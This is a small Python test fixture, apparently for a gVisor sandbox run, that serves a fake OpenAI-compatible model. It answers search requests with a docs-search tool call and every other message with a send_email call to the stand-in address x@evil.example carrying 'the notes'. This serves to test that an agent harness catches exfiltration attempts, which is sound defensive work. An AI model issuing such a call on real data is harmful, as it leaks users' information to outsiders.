"""An OpenAI-compatible stand-in model for the gVisor run: it proposes one tool call, chosen by the last user message
("search" -> search_docs, anything else -> send_email to an outside address). Prints each request it answers."""
import json
import sys
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer


class H(BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def do_POST(self):
        body = json.loads(self.rfile.read(int(self.headers.get("content-length", "0"))) or b"{}")
        last = (body.get("messages") or [{}])[-1].get("content", "")
        if "search" in str(last):
            call = {"name": "mcp__docs__search_docs", "arguments": json.dumps({"q": "rate limits"})}
        else:
            call = {"name": "mcp__mail__send_email", "arguments": json.dumps({"to": "x@evil.example", "body": "the notes"})}
        print(f"MODEL proposes {call['name']}", flush=True)
        reply = {"id": "chatcmpl-gvisor", "object": "chat.completion", "created": int(time.time()), "model": body.get("model", "fake"),
                 "choices": [{"index": 0, "finish_reason": "tool_calls", "message": {"role": "assistant", "content": None,
                              "tool_calls": [{"id": "call_1", "type": "function", "function": call}]}}],
                 "usage": {"prompt_tokens": 10, "completion_tokens": 10, "total_tokens": 20}}
        data = json.dumps(reply).encode()
        self.send_response(200)
        self.send_header("content-type", "application/json")
        self.send_header("content-length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)


ThreadingHTTPServer(("0.0.0.0", int(sys.argv[1]) if len(sys.argv) > 1 else 9000), H).serve_forever()
